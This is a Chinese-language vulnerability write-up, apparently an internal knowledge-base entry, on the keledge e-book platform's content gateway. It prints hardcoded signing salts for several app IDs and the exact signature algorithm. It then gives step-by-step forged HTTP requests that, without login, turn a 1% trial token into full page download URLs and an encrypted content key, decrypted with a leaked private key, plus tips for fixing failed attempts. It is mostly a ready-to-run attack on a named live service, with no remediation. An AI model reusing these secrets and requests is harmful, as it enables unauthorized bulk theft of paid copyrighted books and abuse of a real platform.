# 可知平台（keledge）reader web 内容分发网关签名盐硬编码 → 未登录批量取任意受限电子书

## 一句话
hreader.keledge.com 前端 app.js 硬编码了 reader web 平台（AppId=63、BridgePlatformName=kezhi_h5）的请求签名盐
`jfdxxx6P(^ds*)afdd*`。验证者无需任何登录态即可伪造签名调用内容分发核心接口
`gateway.keledge.com/transfer/aqr/commonauthorize` 与 `/transfer/rsa/create`；且 commonauthorize 对
`AllowReadPercentage=1`（试读 1%）的令牌仍返回全书全量分页下载地址（268 页 SplitFileUrls）与 RSA 加密的
AES 内容密钥。配合父链 GetReadUrl 的硬编码签名（appId=12），未登录即可批量获取并解密任意受限电子书，
整条内容分发鉴权形同虚设。

## 影响面
- 破坏的访问控制（Broken Access Control）+ 硬编码签名密钥。
- 严重度 high；无 CVE；组件为可知平台（keledge）内容分发网关。

## 前置条件
1. 无需任何账号/登录态。
2. 签名盐 `jfdxxx6P(^ds*)afdd*`（reader web，AppId=63、BridgePlatformName=kezhi_h5）来自
   `https://hreader.keledge.com/static/js/app.js` 的 `setTokenStr` 硬编码，静态资源匿名可下。
3. 内容 externalId 可枚举：`/net/content/search`（全库 3082 条）或 `/api/v1/books/{id}`。
4. AuthorToken 由 `https://api.keledge.com/net/content/GetReadUrl`（appId=12 硬编码签名，盐
   `FEyfgrnkQ*!BiwYwY71daq4WQD`）免费换取（见知识库 id=513）。

## 签名算法（务必照抄，错一点报 Code:11）
```
Token = SHA1( 按 key 小写升序排序后、无分隔符拼接 "k=v" 串 + 盐 jfdxxx6P(^ds*)afdd* )
输出：小写 hex；token 参数本身不参与签名。
```

## 复现（无登录态）

### 1) 伪造签名取 RSA 公钥
```
POST /transfer/rsa/create HTTP/1.1
Host: gateway.keledge.com
Content-Type: application/x-www-form-urlencoded

AppId=63&BridgePlatformName=kezhi_h5&ApiName=/rsa/create&timestamp=<utc>&nonce=<uuid>&random=<rand>&appversion=1.9.7&apiversion=1.0&Token=<sha1(sorted(k=v)+jfdxxx6P(^ds*)afdd*)>
```
判据：HTTP 200 且 body 含 `"Success":true` + `"PublicKeyPemStr":"-----BEGIN PUBLIC KEY-----..."`。

### 2) 伪造内容授权（试读 1% 令牌返回全量分页）
```
POST /transfer/aqr/commonauthorize HTTP/1.1
Host: gateway.keledge.com
Content-Type: application/x-www-form-urlencoded

AppId=63&BridgePlatformName=kezhi_h5&commonAuthorzieParameters={"appid":"227","contentexternalid":"P00015-01-9787524002918-Pdf","organizationExternalId":"18-cac87aaf90b04c1b9c511e05a4d9f9fa","AllowReadPercentage":"1","timestamp":"1794415671","AuthorToken":"AA41319643E4BAD970753F48E724E055240BBEF5"}&authorzieParameters={...}&Token=<sha1(...)>
```
判据：HTTP 200 且
```
{"Success":true,"Data":{"NumberOfPages":268,"SplitFileUrls":[268 条, 全部分页],
 "AuthorizeStrategy":{"AllowReadPercentage":1.0,"RealityReadPercentage":0.1},
 "Key":"<RSA-OAEP 加密的 AES 内容密钥>"}}
```

### 3) 下载与解密
```
SplitFileUrls[0] = https://gateway.keledge.com/transfer/filetranslate/shorturl/6b44f3e13b9af4c595ea036dfbc9f2cf/1751a4a1a2d3db8ccf683e7bab672503.pdf?fn=f690229642a2b8bc66e9fbb05793266b
# 该地址 302 →
# https://cnmip.keledge.com:50002/transfer/dcd/net/content/stream?q=<80 字节 AES 密文>&fn=...
```
用 `/rsa/create` 泄漏的 RSA 私钥（另见知识库 id=510 完整私钥泄露）解出 `Key` 中的 AES 密钥，
即可解密任意分页 PDF。

## 失败常见原因
- 盐混用：reader web 是 `jfdxxx6P(^ds*)afdd*`，与 kezhi_web(AppId=7) 的 `OI2W_YeeUw%OHutldsad1xae1`、
  kezhi_admin(AppId=6) 的 `23LKIUHyjn&*(tfs`、appId=12 的 `FEyfgrnkQ*!BiwYwY71daq4WQD` 均不同。
- 排序规则：按 key 小写升序、`k=v` 无分隔符直拼，勿带 `&` 或空格。
- `commonAuthorzieParameters` 是 json 字符串，需 URL-encode；字段名拼写含 "zie"（commonAuthorzieParameters）照抄勿改。
- `AllowReadPercentage="1"` 是试读 1%，但服务端 URL 生成层不按比例裁剪、仍返回全量 SplitFileUrls——这是核心问题，
  也是本条目与其它"签名伪造"条目的差异点。

## 来源
- 任务 task#8，验证机 /opt/artex/data/tasks/8/i4451，2026-11-11 Python requests 复现。
- 签名盐逆向自 https://hreader.keledge.com/static/js/app.js 的 setTokenStr。
- 入口：https://gateway.keledge.com/transfer/aqr/commonauthorize